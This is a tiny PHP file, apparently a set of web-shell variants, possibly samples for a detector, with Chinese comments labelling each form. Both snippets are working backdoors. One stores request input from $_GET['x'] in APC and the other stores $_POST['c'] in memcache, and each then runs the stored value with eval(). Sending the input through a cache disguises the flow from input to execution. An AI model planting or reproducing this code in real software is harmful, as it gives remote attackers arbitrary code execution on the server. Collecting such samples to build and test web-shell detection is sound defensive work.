<?php
// apc 写入再读出
apc_store('cmd', $_GET['x']);
eval(apc_fetch('cmd'));

// memcache 扩展形态：键在参数 1
memcache_set($m, 'shell', $_POST['c']);
eval(memcache_get($m, 'shell'));
